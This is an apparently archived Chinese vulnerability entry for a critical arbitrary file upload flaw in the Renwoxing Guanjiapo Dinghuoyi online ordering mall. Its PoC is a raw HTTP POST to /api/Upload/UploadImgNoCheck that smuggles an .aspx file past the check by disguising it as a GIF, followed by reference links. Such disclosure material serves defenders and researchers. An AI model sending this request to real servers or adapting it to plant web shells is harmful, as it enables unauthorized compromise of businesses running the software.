---
title: 任我行 管家婆订货易在线订货商城系统 /api/Upload/UploadImgNoCheck 存在文件上传漏洞
cve: ''
severity: 严重
type: ''
vendor: ''
product: 任我行 算法软件
published: '2024-11-29'
poc: Public
language: http
source: https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=13503
biupoc_url: https://poc.biu.life/ti/0vXmElR0ZYQ_zR-cvYnaZhmpfAZZnRdp4xI91goD2zqbhIKj5Z2D2PP7vzSBC6N1iALvEqcXr0y2IhXWQWLkOPXFLRjjV2tHtn2jJBbI5v2REDTvYRp7-a5E6semCU7FsTj4qzvbqZ6XZxEVo7EJo9RxDSAbxo-d6lN6PVYN
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%AE%A1%E5%AE%B6%E5%A9%86/%E7%AE%A1%E5%AE%B6%E5%A9%86%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8EUploadImgNoCheck%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.aqtd.com/nd.jsp?id=7929
- http://download.csdn.net/blog/column/10118303/144094593
- https://cn-sec.com/archives/3516529.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E4%BB%BB%E6%88%91%E8%A1%8C-%E7%AE%A1%E5%AE%B6%E5%A9%86-%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8E-SelectImage.aspx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5353.html
- https://cn-sec.com/archives/2638447.html
---

# 任我行 管家婆订货易在线订货商城系统 /api/Upload/UploadImgNoCheck 存在文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0vXmElR0ZYQ_zR-cvYnaZhmpfAZZnRdp4xI91goD2zqbhIKj5Z2D2PP7vzSBC6N1iALvEqcXr0y2IhXWQWLkOPXFLRjjV2tHtn2jJBbI5v2REDTvYRp7-a5E6semCU7FsTj4qzvbqZ6XZxEVo7EJo9RxDSAbxo-d6lN6PVYN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **影响产品**：任我行 算法软件
- **收录日期**：2024-11-29
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```http
POST /api/Upload/UploadImgNoCheck?m_server_name=ShopUserImg HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Length: 195
Content-Type: multipart/form-data; boundary=9463d22c3a07c1abba99eba6b392cc91
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

--9463d22c3a07c1abba99eba6b392cc91
Content-Disposition: form-data; name="Filedata"; filename="bpor8tnhz9.aspx"
Content-Type: image/jpeg

GIF89a
testxep
--9463d22c3a07c1abba99eba6b392cc91--
```

独立文件：[`pocs/2024/2024_任我行-管家婆订货易在线订货商城系统-api-upload-uploadimgnocheck-存在文件上传漏洞.http`](../../pocs/2024/2024_任我行-管家婆订货易在线订货商城系统-api-upload-uploadimgnocheck-存在文件上传漏洞.http)


## 参考链接

- 来源：https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=13503
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%AE%A1%E5%AE%B6%E5%A9%86/%E7%AE%A1%E5%AE%B6%E5%A9%86%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8EUploadImgNoCheck%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.aqtd.com/nd.jsp?id=7929
- http://download.csdn.net/blog/column/10118303/144094593
- https://cn-sec.com/archives/3516529.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E4%BB%BB%E6%88%91%E8%A1%8C-%E7%AE%A1%E5%AE%B6%E5%A9%86-%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8E-SelectImage.aspx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5353.html
- https://cn-sec.com/archives/2638447.html
